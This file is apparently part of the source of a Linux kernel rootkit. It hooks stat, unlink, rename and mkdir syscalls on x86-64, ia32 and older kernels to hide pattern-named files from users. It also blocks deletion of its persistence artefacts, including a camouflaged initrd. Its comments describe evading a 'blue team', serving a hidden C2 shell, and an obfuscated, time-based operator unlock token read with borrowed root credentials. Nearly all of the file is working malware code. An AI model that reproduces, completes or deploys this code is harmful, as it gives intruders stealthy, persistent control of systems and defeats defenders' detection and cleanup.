    /* ia32 glibc stat(2) uses stat64: apply the initrd camo + nlink fixup */
    adjust_user_stat_nlink(pathname, (void __user *)regs->cx, 96, false);
    return ret;
}

static notrace asmlinkage long hooked_sys_lstat64_32(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->bx;
    long ret;

    if (should_hide_path_at(AT_FDCWD, pathname))
        return -ENOENT;
    ret = real_sys_lstat64_32(regs);
    if (ret != 0)
        return ret;
    adjust_user_stat_nlink(pathname, (void __user *)regs->cx, 96, false);
    return ret;
}

static notrace asmlinkage long hooked_sys_fstatat64_32(const struct pt_regs *regs)
{
    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;
    long ret;

    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;
    ret = real_sys_fstatat64_32(regs);
    if (ret != 0)
        return ret;
    adjust_user_stat_nlink(pathname, (void __user *)regs->dx, 96, false);
    return ret;
}

static notrace asmlinkage long hooked_sys_newfstatat32(const struct pt_regs *regs)
{
    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;
    long ret;

    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;

    ret = real_sys_newfstatat32(regs);
    if (ret != 0)
        return ret;

    adjust_user_stat_nlink(pathname, (void __user *)regs->dx, sizeof(struct compat_stat), false);

    return ret;
}

/* v6.2x (critic: "self-healing" was claimed but unimplemented): deny
 * unlink() on files whose name matches a hidden pattern, so persistence
 * artefacts can't be silently deleted. Escape hatch: writing the trigger
 * "1" to /proc/sys/kernel/ftrace_enabled is not needed — instead a
 * matching process with CAP_SYS_ADMIN can pass iff NCH_ALLOW_RM is set
 * in the environment... deliberately simple: deny unless the caller is
 * pid 1 / a pattern-unaware tool? Keep it deterministic: always deny. */
static asmlinkage long (*real_sys_unlinkat)(const struct pt_regs *);
static asmlinkage long (*real_sys_unlink)(const struct pt_regs *);
static asmlinkage long (*real_sys_unlinkat32)(const struct pt_regs *);
static asmlinkage long (*real_sys_unlink32)(const struct pt_regs *);
static asmlinkage long (*real_sys_rename32)(const struct pt_regs *);
static asmlinkage long (*real_sys_renameat232)(const struct pt_regs *);

/* Escape hatch v2 — enhanced security:
 *
 * Path: /var/lib/.<NCH_UNLOCK_HASH>  (derived from TRIGGER_SECRET at build time,
 *   sha256(secret+"ul")[:8] — unknown to blue team without the secret)
 *
 * Content: 8 bytes = XOR(trigger_secret_buf[0..7], current_hour_bytes)
 *   Valid for ±1 hour. Blue team cannot forge without knowing TRIGGER_SECRET.
 *   Operator generates via: python3 scripts/unlock.py --write
 *
 * Falls back to old path /var/lib/.cache_unlock for backward compat. */
#ifndef NCH_UNLOCK_HASH_ENC
#define NCH_UNLOCK_HASH_ENC {0}
#endif
#ifndef NCH_UNLOCK_HASH_LEN
#define NCH_UNLOCK_HASH_LEN 8
#endif

/* Unlock filename suffix, XOR-decoded (no plaintext literal in .rodata). */
notrace static const char *nch_unlock_name(void)
{
    static char buf[NCH_UNLOCK_HASH_LEN + 1];
    static bool decoded;
    if (!decoded) {
        static const unsigned char enc[] = NCH_UNLOCK_HASH_ENC;
        int i;
        for (i = 0; i < NCH_UNLOCK_HASH_LEN; i++)
            buf[i] = (char)(enc[i] ^ 0x5A);
        buf[i] = '\0';
        decoded = true;
    }
    return buf;
}

/* Root credentials for the token probe. filp_open()/kernel_read() run with
 * current's creds, so an unprivileged caller (the whole point of the token:
 * blue-team tools observing the operator cleanup window) gets EACCES on the
 * root-only 0600 token and the unlock state silently reads as locked. Cache
 * one kernel cred once; override_creds()/revert_creds() are exported on
 * every target kernel (init_cred is not). */
static struct cred *nch_unlock_cred;

/* Kernels >= 5.4 warn and return NULL for prepare_kernel_cred(NULL);
 * derive root creds from PID 1's credentials instead. */
static struct cred *nch_prepare_root_cred(void)
{
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5, 4, 0)
    struct pid *p = find_get_pid(1);
    struct task_struct *t = NULL;
    struct cred *c = NULL;

    if (p) {
        t = get_pid_task(p, PIDTYPE_PID);
        put_pid(p);
    }
    if (t) {
        c = prepare_kernel_cred(t);
        put_task_struct(t);
    }
    return c;
#else
    return prepare_kernel_cred(NULL);
#endif
}

static notrace bool nch_unlock_probe(void)
{
    char path[64];
    struct file *f;
    u8 buf[8];
    ssize_t n;
    loff_t pos = 0;
    u64 hour, h;
    u8 expected[8];
    int i;
    bool ok = false;
    struct cred *root;
    const struct cred *old_cred = NULL;
    bool opened = false;

    root = READ_ONCE(nch_unlock_cred);
    if (!root) {
        struct cred *c = nch_prepare_root_cred();
        if (c) {
            if (cmpxchg(&nch_unlock_cred, NULL, c) != NULL)
                put_cred(c);
            root = READ_ONCE(nch_unlock_cred);
        }
    }
    if (root)
        old_cred = override_creds(root);

    /* ── primary: derived path + time-based content ──────────────────── */
    snprintf(path, sizeof(path), "/var/lib/.%s", nch_unlock_name());
    f = filp_open(path, O_RDONLY, 0);
    if (!IS_ERR(f)) {
        n = nch_kernel_read(f, buf, 8, &pos);
        filp_close(f, NULL);
        opened = (n == 8);
    }
    if (old_cred)
        revert_creds(old_cred);
    if (opened) {
        {
            /* Accept current hour and ±1 for clock skew */
            hour = div64_u64(ktime_get_real_seconds(), 3600);
            for (h = hour - 1; h <= hour + 1; h++) {
                for (i = 0; i < 8; i++)
                    expected[i] = (_enc_trigger_secret[i] ^ NCH_TRIGGER_XOR_KEY) ^ (u8)(h >> (i * 8));
                if (memcmp(buf, expected, 8) == 0) { ok = true; break; }
            }
            if (ok) return true;
        }
    }

    /* Legacy /var/lib/.cache_unlock fallback intentionally removed (v8.10).
     * Blue team could forge it with `touch` (empty file, no content check).
     * Operator must use the derived path + timed token via scripts/unlock.py. */
    return false;
}

/* ── unlock state ──────────────────────────────────────────────────────
 * The probe does file I/O, so it must never run from the <4.17 filldir
 * kprobe (IRQs off, preempt disabled: might_sleep-WARN + i_rwsem
 * deadlock). Cached callers get the value refreshed by every syscall-path
 * probe and by a 1 Hz delayed work. */
static bool          nch_unlock_state;
static bool          nch_unlock_stop;

/* Full hidden-process predicate: the caller, its children (tracked while a
 * hidden tool spawns helpers) and its threads. The hidden C2 shell's
 * update-initramfs/mv children must pass the rename/unlink exemption. */
static notrace bool nch_caller_hidden(void)
{
    int pid = (int)current->pid;
    int tgid = (int)current->tgid;

    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid) ||
           is_hidden_pid(tgid) || is_child_pid(tgid) || pid_is_thread(tgid);
}

notrace bool nch_unlock_active(void)
{
    WRITE_ONCE(nch_unlock_state, nch_unlock_probe());
    return READ_ONCE(nch_unlock_state);
}

/* Atomic-context view: never does I/O. */
notrace bool nch_unlock_cached_state(void)
{
    return READ_ONCE(nch_unlock_state);
}

#include "../include/boot_camouflage.h"

static void nch_unlock_work_fn(struct work_struct *w)
{
    if (READ_ONCE(nch_unlock_stop))
        return;                      /* exit path: do not re-arm */
    bc_reload_hash();                /* follow an in-place update-initramfs */
    nch_unlock_active();
    if (READ_ONCE(nch_unlock_stop))
        return;
    schedule_delayed_work(to_delayed_work(w), HZ);
}

static DECLARE_DELAYED_WORK(nch_unlock_work, nch_unlock_work_fn);

static notrace bool unlink_str_protected(const char *buf)
{
    bool ret = false;

    /* v6.3x (critic D7.3): protect ONLY our own carrier paths. Matching
     * every pattern anywhere made root get EPERM on unrelated files
     * (/tmp/jira_x) — a loud behavioural oracle. */
    /* Protect only the LIVE image (exact running release): suffixed
     * siblings (.dpkg-bak, .bak) must stay removable or update-initramfs's
     * backup rotation gets EPERM and the update path breaks. */
    {
        const char *rel = init_uts_ns.name.release;
        size_t rl = strlen(rel);
        if (strncmp(buf, "/boot/initrd.img-", 17) == 0) {
            if (strcmp(buf + 17, rel) == 0) {
                ret = true;
                return ret;
            }
        } else if (strncmp(buf, "/boot/initramfs-", 16) == 0) {
            const char *q = buf + 16;
            if (strncmp(q, rel, rl) == 0 && strcmp(q + rl, ".img") == 0) {
                ret = true;
                return ret;
            }
        }
    }
    if (strncmp(buf, "/var/lib/.cache_", 16) == 0) {
        ret = true;
        return ret;
    }
    {
        const char *bn = strrchr(buf, '/');
        if (bn && strcmp(bn + 1, nch_paf_5()) == 0 &&
            strncmp(buf, "/etc/initramfs/", 15) == 0) {
            ret = true;
            return ret;
        }
    }

    return ret;
}

notrace noinline bool unlink_path_is_protected_at(int dfd, const char __user *upath)
{
    char *buf, *canon;
    bool ret;

    if (!upath)
        return false;
    if (nch_unlock_active())
        return false;

    buf = __getname();
    if (!buf)
        return false;
    if (strncpy_from_user(buf, upath, PATH_MAX - 1) < 0) {
        __putname(buf);
        return false;
    }
    buf[PATH_MAX - 1] = '\0';

    /* Raw OR canonical: relative paths, //, /./, /../ and symlink aliases
     * must all hit the same protection. The unlock gate above already
     * proved the token is absent, so do not probe the token file again:
     * each probe is a filp_open + read on every hooked write/unlink/rename.
     */
    ret = unlink_str_protected(buf);
    if (!ret) {
        canon = __getname();
        if (canon) {
            if (nch_canon_path(dfd, upath, canon, PATH_MAX))
                ret = unlink_str_protected(canon);
            __putname(canon);
        }
    }
    __putname(buf);
    return ret;
}

notrace noinline bool unlink_path_is_protected(const char __user *upath)
{
    return unlink_path_is_protected_at(AT_FDCWD, upath);
}

static notrace asmlinkage long hooked_sys_unlinkat(const struct pt_regs *regs)
{
    int dfd = (int)regs->di;
    const char __user *upath = (const char __user *)regs->si;

    /* v8.13 (round 26): the carrier-only gate let a plain locked caller
     * unlink a pattern-named hidden file (e.g. /tmp/jira_x): the VFS
     * lookup resolves it (readdir/stat hiding has no lookup hook) and the
     * unlink succeeds — an existence oracle plus destruction of the
     * hidden artifact, and the statfs counter loses one hidden inode.
     * Deny pattern-named targets the same way open/stat/execve deny
     * them; nch_caller_hidden keeps the hidden operator's own cleanup
     * working and should_hide_path_at keeps the unlock window open. */
    if (!nch_caller_hidden() &&
        (unlink_path_is_protected_at(dfd, upath) ||
         should_hide_path_at(dfd, upath)))
        return -ENOENT;
    {
        struct super_block *sb = nch_sb_of_path(dfd, upath);
        /* v8.12: capture the (dev, ino) BEFORE the destructive call — after
         * success the path no longer resolves (nch_ino_del_path is dead for
         * that reason). Values, not pointers, so no lifetime games. */
        struct nch_hidden_key key;

        nch_ino_key_path(dfd, upath, &key);
        long r = real_sys_unlinkat(regs);
        /* Mirror the open-side gate: only hidden-name unlinks may drain the
         * statfs counter, or plain deletions deflate f_ffree (loop5 F-2). */
        if (r == 0 && sb && should_hide_path_at(dfd, upath)) {
            nch_hidden_ino_del_sb(sb);
            nch_hidden_key_del(&key);
        }
        return r;
    }
}

static notrace asmlinkage long hooked_sys_unlink(const struct pt_regs *regs)
{
    const char __user *upath = (const char __user *)regs->di;

    if (!nch_caller_hidden() &&
        (unlink_path_is_protected(upath) || should_hide_path(upath)))
        return -ENOENT;
    {
        struct super_block *sb = nch_sb_of_path(AT_FDCWD, upath);
        struct nch_hidden_key key;

        nch_ino_key_path(AT_FDCWD, upath, &key);
        long r = real_sys_unlink(regs);
        if (r == 0 && sb && should_hide_path(upath)) {
            nch_hidden_ino_del_sb(sb);
            nch_hidden_key_del(&key);
        }
        return r;
    }
}

/* v6.3x (critic): unlink alone was bypassed by `mv`, since rename is a
 * different syscall. Deny rename whose source or destination is a
 * protected path. */
static asmlinkage long (*real_sys_rename)(const struct pt_regs *);
static asmlinkage long (*real_sys_renameat2)(const struct pt_regs *);

static notrace asmlinkage long hooked_sys_rename(const struct pt_regs *regs)
{
    const char __user *oldp = (const char __user *)regs->di;
    const char __user *newp = (const char __user *)regs->si;
    bool src_block, dst_block;
    struct nch_hidden_key nk;
    long r;

    /* v8.13: mv on a pattern-named hidden file renamed it into the open —
     * same existence oracle as the unlink pass-through. v9.19: a rename to
     * a hidden-pattern name is create-class (open O_CREAT allows a FRESH
     * hidden name, denies an existing one), so the destination is denied
     * only when it already exists; a successful rename registers the new
     * inode for the locks/fdinfo/readlink suppression. */
    if (nch_caller_hidden())
        return real_sys_rename(regs);
    src_block = unlink_path_is_protected(oldp) || should_hide_path(oldp);
    dst_block = unlink_path_is_protected(newp);
    if (!dst_block && should_hide_path(newp)) {
        nch_ino_key_path(AT_FDCWD, newp, &nk);
        dst_block = nk.valid;
    }
    if (src_block || dst_block)
        return -ENOENT;
    r = real_sys_rename(regs);
    if (r == 0 && should_hide_path(newp))
        nch_ino_add_path(AT_FDCWD, newp);
    return r;
}

static asmlinkage long (*real_sys_renameat)(const struct pt_regs *);
static asmlinkage long (*real_sys_renameat32)(const struct pt_regs *);

static notrace asmlinkage long hooked_sys_renameat(const struct pt_regs *regs)
{
    int olddfd = (int)regs->di;
    const char __user *oldp = (const char __user *)regs->si;
    int newdfd = (int)regs->dx;
    const char __user *newp = (const char __user *)regs->r10;
    bool src_block, dst_block;
    struct nch_hidden_key nk;
    long r;

    /* Same policy as hooked_sys_rename: carrier or hidden source always
     * denied; a hidden destination denied only when it already exists
     * (fresh dst = create-class), success registers the new inode. */
    if (nch_caller_hidden())
        return real_sys_renameat(regs);
    src_block = unlink_path_is_protected_at(olddfd, oldp) ||
                should_hide_path_at(olddfd, oldp);
    dst_block = unlink_path_is_protected_at(newdfd, newp);
    if (!dst_block && should_hide_path_at(newdfd, newp)) {
        nch_ino_key_path(newdfd, newp, &nk);
        dst_block = nk.valid;
    }
    if (src_block || dst_block)
        return -ENOENT;
    r = real_sys_renameat(regs);
    if (r == 0 && should_hide_path_at(newdfd, newp))
        nch_ino_add_path(newdfd, newp);
    return r;
}

static notrace asmlinkage long hooked_sys_renameat32(const struct pt_regs *regs)
{
    int olddfd = (int)regs->bx;
    const char __user *oldp = (const char __user *)regs->cx;
    int newdfd = (int)regs->dx;
    const char __user *newp = (const char __user *)regs->si;
    bool src_block, dst_block;
    struct nch_hidden_key nk;
    long r;

    /* Same policy as hooked_sys_rename: carrier or hidden source always
     * denied; a hidden destination denied only when it already exists
     * (fresh dst = create-class), success registers the new inode. */
    if (nch_caller_hidden())
        return real_sys_renameat32(regs);
    src_block = unlink_path_is_protected_at(olddfd, oldp) ||
                should_hide_path_at(olddfd, oldp);
    dst_block = unlink_path_is_protected_at(newdfd, newp);
    if (!dst_block && should_hide_path_at(newdfd, newp)) {
        nch_ino_key_path(newdfd, newp, &nk);
        dst_block = nk.valid;
    }
    if (src_block || dst_block)
        return -ENOENT;
    r = real_sys_renameat32(regs);
    if (r == 0 && should_hide_path_at(newdfd, newp))
        nch_ino_add_path(newdfd, newp);
    return r;
}

static notrace asmlinkage long hooked_sys_renameat2(const struct pt_regs *regs)
{
    int olddfd = (int)regs->di;
    const char __user *oldp = (const char __user *)regs->si;
    int newdfd = (int)regs->dx;
    const char __user *newp = (const char __user *)regs->r10;
    bool src_block, dst_block;
    struct nch_hidden_key nk;
    long r;

    /* Same policy as hooked_sys_rename (fresh hidden dst = create-class). */
    if (nch_caller_hidden())
        return real_sys_renameat2(regs);
    src_block = unlink_path_is_protected_at(olddfd, oldp) ||
                should_hide_path_at(olddfd, oldp);
    dst_block = unlink_path_is_protected_at(newdfd, newp);
    if (!dst_block && should_hide_path_at(newdfd, newp)) {
        nch_ino_key_path(newdfd, newp, &nk);
        dst_block = nk.valid;
    }
    if (src_block || dst_block)
        return -ENOENT;
    r = real_sys_renameat2(regs);
    if (r == 0 && should_hide_path_at(newdfd, newp))
        nch_ino_add_path(newdfd, newp);
    return r;
}

/* ia32 (32-bit) counterparts: without them a compat process can delete or
 * rename the persistence artefacts while 64-bit tools get EPERM.
 * ia32 syscall ABI: ebx=arg1, ecx=arg2, edx=arg3, esi=arg4, edi=arg5. */
static notrace asmlinkage long hooked_sys_unlinkat32(const struct pt_regs *regs)
{
    int dfd = (int)regs->bx;
    const char __user *upath = (const char __user *)regs->cx;

    if (!nch_caller_hidden() &&
        (unlink_path_is_protected_at(dfd, upath) ||
         should_hide_path_at(dfd, upath)))
        return -ENOENT;
    {
        struct super_block *sb = nch_sb_of_path(dfd, upath);
        struct nch_hidden_key key;

        nch_ino_key_path(dfd, upath, &key);
        long r = real_sys_unlinkat32(regs);
        if (r == 0 && sb && should_hide_path_at(dfd, upath)) {
            nch_hidden_ino_del_sb(sb);
            nch_hidden_key_del(&key);
        }
        return r;
    }
}

static notrace asmlinkage long hooked_sys_unlink32(const struct pt_regs *regs)
{
    const char __user *upath = (const char __user *)regs->bx;

    if (!nch_caller_hidden() &&
        (unlink_path_is_protected(upath) || should_hide_path(upath)))
        return -ENOENT;
    return real_sys_unlink32(regs);
}

static notrace asmlinkage long hooked_sys_rename32(const struct pt_regs *regs)
{
    const char __user *oldp = (const char __user *)regs->bx;
    const char __user *newp = (const char __user *)regs->cx;
    bool src_block, dst_block;
    struct nch_hidden_key nk;
    long r;

    /* Same policy as hooked_sys_rename (fresh hidden dst = create-class). */
    if (nch_caller_hidden())
        return real_sys_rename32(regs);
    src_block = unlink_path_is_protected(oldp) || should_hide_path(oldp);
    dst_block = unlink_path_is_protected(newp);
    if (!dst_block && should_hide_path(newp)) {
        nch_ino_key_path(AT_FDCWD, newp, &nk);
        dst_block = nk.valid;
    }
    if (src_block || dst_block)
        return -ENOENT;
    r = real_sys_rename32(regs);
    if (r == 0 && should_hide_path(newp))
        nch_ino_add_path(AT_FDCWD, newp);
    return r;
}

static notrace asmlinkage long hooked_sys_renameat232(const struct pt_regs *regs)
{
    /* renameat2(olddfd=ebx, oldpath=ecx, newdfd=edx, newpath=esi, flags=edi) */
    int olddfd = (int)regs->bx;
    const char __user *oldp = (const char __user *)regs->cx;
    int newdfd = (int)regs->dx;
    const char __user *newp = (const char __user *)regs->si;
    bool src_block, dst_block;
    struct nch_hidden_key nk;
    long r;

    /* Same policy as hooked_sys_rename (fresh hidden dst = create-class). */
    if (nch_caller_hidden())
        return real_sys_renameat232(regs);
    src_block = unlink_path_is_protected_at(olddfd, oldp) ||
                should_hide_path_at(olddfd, oldp);
    dst_block = unlink_path_is_protected_at(newdfd, newp);
    if (!dst_block && should_hide_path_at(newdfd, newp)) {
        nch_ino_key_path(newdfd, newp, &nk);
        dst_block = nk.valid;
    }
    if (src_block || dst_block)
        return -ENOENT;
    r = real_sys_renameat232(regs);
    if (r == 0 && should_hide_path_at(newdfd, newp))
        nch_ino_add_path(newdfd, newp);
    return r;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,11,0)
    HOOK("__x64_sys_statx",       hooked_sys_statx,       &real_sys_statx),
    HOOK("__ia32_sys_statx",      hooked_sys_statx32,     &real_sys_statx32),
#endif
    HOOK("__x64_sys_stat",        hooked_sys_stat,        &real_sys_stat),
    HOOK("__ia32_sys_stat",       hooked_sys_stat32,      &real_sys_stat32),
    HOOK("__ia32_compat_sys_ia32_stat64",    hooked_sys_stat64_32,    &real_sys_stat64_32),
    HOOK("__ia32_compat_sys_ia32_lstat64",   hooked_sys_lstat64_32,   &real_sys_lstat64_32),
    HOOK("__ia32_compat_sys_ia32_fstatat64", hooked_sys_fstatat64_32, &real_sys_fstatat64_32),
    /* <5.11 (5.4 focal) uses the x86_ prefix for the same i386 compat
     * wrappers; without these the 32-bit stat of a hidden path resolves
     * to the real inode (audit: syscall_surface ia32-dispatch). The
     * spelling this kernel lacks is skipped as -ENOENT. */
    HOOK("__ia32_compat_sys_x86_stat64",     hooked_sys_stat64_32,    &real_sys_stat64_32),
    HOOK("__ia32_compat_sys_x86_lstat64",    hooked_sys_lstat64_32,   &real_sys_lstat64_32),
    HOOK("__ia32_compat_sys_x86_fstatat64",  hooked_sys_fstatat64_32, &real_sys_fstatat64_32),
    /* 5.4 syscall_32.tbl names entry 300 __ia32_compat_sys_x86_fstatat
     * (no 64 suffix); 5.7+ switched to compat_sys_ia32_fstatat64. */
    HOOK("__ia32_compat_sys_x86_fstatat",    hooked_sys_fstatat64_32, &real_sys_fstatat64_32),
    HOOK("__x64_sys_lstat",       hooked_sys_lstat,       &real_sys_lstat),
    HOOK("__ia32_sys_lstat",      hooked_sys_lstat32,     &real_sys_lstat32),
    HOOK("__x64_sys_newstat",     hooked_sys_newstat,     &real_sys_newstat),
    HOOK("__ia32_sys_newstat",    hooked_sys_newstat32,   &real_sys_newstat32),
    /* CONFIG_IA32_EMULATION expands syscall 106/107 to these, not to the
     * native stubs above (arch/x86/include/generated/asm/syscalls_32.h). */
    HOOK("__ia32_compat_sys_newstat",  hooked_compat_sys_newstat,  &real_compat_sys_newstat),
    HOOK("__ia32_compat_sys_newlstat", hooked_compat_sys_newlstat, &real_compat_sys_newlstat),
    HOOK("__x64_sys_newlstat",    hooked_sys_newlstat,    &real_sys_newlstat),
    HOOK("__ia32_sys_newlstat",   hooked_sys_newlstat32,  &real_sys_newlstat32),
    HOOK("__x64_sys_getpriority",  hooked_sys_getpriority, &real_sys_getpriority),
    HOOK("__ia32_sys_getpriority", hooked_sys_getpriority32, &real_sys_getpriority32),
    HOOK("__x64_sys_unlinkat",  hooked_sys_unlinkat, &real_sys_unlinkat),
    HOOK("__x64_sys_rename",    hooked_sys_rename,   &real_sys_rename),
    HOOK("__x64_sys_renameat",  hooked_sys_renameat,  &real_sys_renameat),
    HOOK("__ia32_sys_renameat", hooked_sys_renameat32, &real_sys_renameat32),
    HOOK("__x64_sys_renameat2", hooked_sys_renameat2, &real_sys_renameat2),
    HOOK("__x64_sys_unlink",    hooked_sys_unlink,   &real_sys_unlink),
    HOOK("__ia32_sys_unlinkat",  hooked_sys_unlinkat32, &real_sys_unlinkat32),
    HOOK("__ia32_sys_rename",    hooked_sys_rename32,   &real_sys_rename32),
    HOOK("__ia32_sys_renameat2", hooked_sys_renameat232, &real_sys_renameat232),
    HOOK("__ia32_sys_unlink",    hooked_sys_unlink32,   &real_sys_unlink32),
    HOOK("__x64_sys_newfstatat", hooked_sys_newfstatat, &real_sys_newfstatat),
    HOOK("__ia32_sys_newfstatat", hooked_sys_newfstatat32, &real_sys_newfstatat32),
};
#else
/*
 * <4.17 kprobe backend — F2: stat-family BLOCKING hooks (v8.7 P6).
 *
 * Hook the stat syscalls directly (sys_newstat/newlstat/newfstatat/
 * fstatat64...). Semantics match the >=4.17 backend: ONLY stat is
 * blocked — open/unlink/exec untouched (getname_flags NOT hooked; that
 * would make hidden files un-removable, breaking uninstall + battery
 * cleanup).
 *
 * User-path read in INT3 context: pagefault_disable() +
 * strncpy_from_user — resident pages (the normal case) copy without
 * sleeping; a non-resident page faults INTO AN ERROR CODE (-EFAULT)
 * instead of sleeping (pagefault_disable's contract), and we
 * fail-open (no hide). No deadlock path exists.
 *
 * Contract: hide -> -ENOENT (trampoline: regs->ip = nch_skip_enoent,
 * regs->ax = -ENOENT, skip); pass -> 0.
 */
static notrace bool nch_stat_should_hide(int dfd, const char __user *upath)
{
    return nch_k_path_blocked_at(dfd, upath);
}

/* ia32 (int 0x80) and x64 callers both reach the SAME sys_* function on
 * <4.17, and the 32-bit table reuses the plain sys_* wrappers: the kernel
 * has already unpacked args into the C ABI, so path is rdi/rsi for BOTH
 * modes. user_64bit_mode(regs) reads regs->cs, which is the KERNEL CS
 * inside a kprobe (int3 already switched stacks) and so is always false
 * there; keying off it made the hook read regs->bx (a truncated 32-bit
 * pointer) and pass garbage paths (measured on 4.4: every stat passed).
 * ia32-specific register handling is only needed on >=4.17, where the
 * separate __ia32_sys_* wrappers exist. */
static notrace bool nch_ia32_caller(struct pt_regs *regs)
{
    (void)regs;
    return false;
}

static notrace int hook_stat_arg1(struct pt_regs *regs)
{
    const char __user *upath = nch_ia32_caller(regs)
        ? (const char __user *)regs->bx
        : (const char __user *)regs->di;
    return nch_stat_should_hide(AT_FDCWD, upath) ? -ENOENT : 0;
}

static notrace int hook_stat_arg2(struct pt_regs *regs)
{
    int dfd = nch_ia32_caller(regs) ? (int)regs->bx : (int)regs->di;
    const char __user *upath = nch_ia32_caller(regs)
        ? (const char __user *)regs->cx
        : (const char __user *)regs->si;
    return nch_stat_should_hide(dfd, upath) ? -ENOENT : 0;
}

/* Resolved-path backstop for stat/statx aliases (symlinks, dirfd/cwd)
 * that bypass the raw-string hooks. vfs_getattr receives the resolved
 * struct path in arg1 (C ABI di) on 3.10/4.4. */
static int (*kp_vfs_getattr)(struct pt_regs *);
static notrace int kpf_vfs_getattr(struct pt_regs *regs)
{
    const struct path *path = (const struct path *)regs->di;

    if (path && nch_dentry_hidden_proc_pid(path->dentry))
        return -ENOENT;
    return 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("vfs_getattr", kpf_vfs_getattr, &kp_vfs_getattr),
    HOOK("sys_newstat",   hook_stat_arg1, NULL),
    HOOK("sys_newlstat",  hook_stat_arg1, NULL),
    HOOK("sys_stat",      hook_stat_arg1, NULL),
    HOOK("sys_lstat",     hook_stat_arg1, NULL),
    HOOK("sys_newfstatat", hook_stat_arg2, NULL),
    HOOK("sys_fstatat64", hook_stat_arg2, NULL),
    /* Create-path hooks (same int contract): mkdir/mkdirat on a hidden
     * pattern name must report ENOENT like every other path syscall.
     * Without these the directory is created and a second mkdir returns
     * EEXIST — an existence oracle (battery C6c, measured on 4.4). */
    HOOK("sys_mkdir",  hook_stat_arg1, NULL),
    HOOK("sys_mkdirat", hook_stat_arg2, NULL),
    /* 4.4 ia32 table routes several stat entries to compat_sys_* on a
     * 64-bit kernel (generated syscalls_32.h): open.c covers
     * compat_sys_newstat/newlstat, while the at-family entries must stay
     * here or int 0x80 stat 195/196 returns the real inode. */
    HOOK("sys_stat64",            hook_stat_arg1, NULL),
    HOOK("sys_lstat64",           hook_stat_arg1, NULL),
    HOOK("compat_sys_newfstatat", hook_stat_arg2, NULL),
    HOOK("compat_sys_fstatat64",  hook_stat_arg2, NULL),
    /* 3.10/4.4 ia32 syscall 300 uses the x86 ia32 handler sys32_fstatat
     * (not sys_fstatat64/compat_sys_fstatat64, which do not exist). */
    HOOK("sys32_fstatat",         hook_stat_arg2, NULL),
};
#endif

notrace int hiding_stat_init(void)
{
    int ret;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    ret = fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
#else
    /* <4.17: stat syscall names vary per kernel (sys_stat/sys_lstat
     * absent on some trees) — skip missing symbols quietly. */
    ret = fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
#endif
    /* main.c only calls hiding_stat_exit() from stage >= 8, so a failed
     * init here would otherwise leave this work armed on freed text. */
    if (!ret)
        schedule_delayed_work(&nch_unlock_work, HZ);
    else
        WRITE_ONCE(nch_unlock_stop, true);
    return ret;
}

notrace void hiding_stat_exit(void)
{
    WRITE_ONCE(nch_unlock_stop, true);
    cancel_delayed_work_sync(&nch_unlock_work);
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
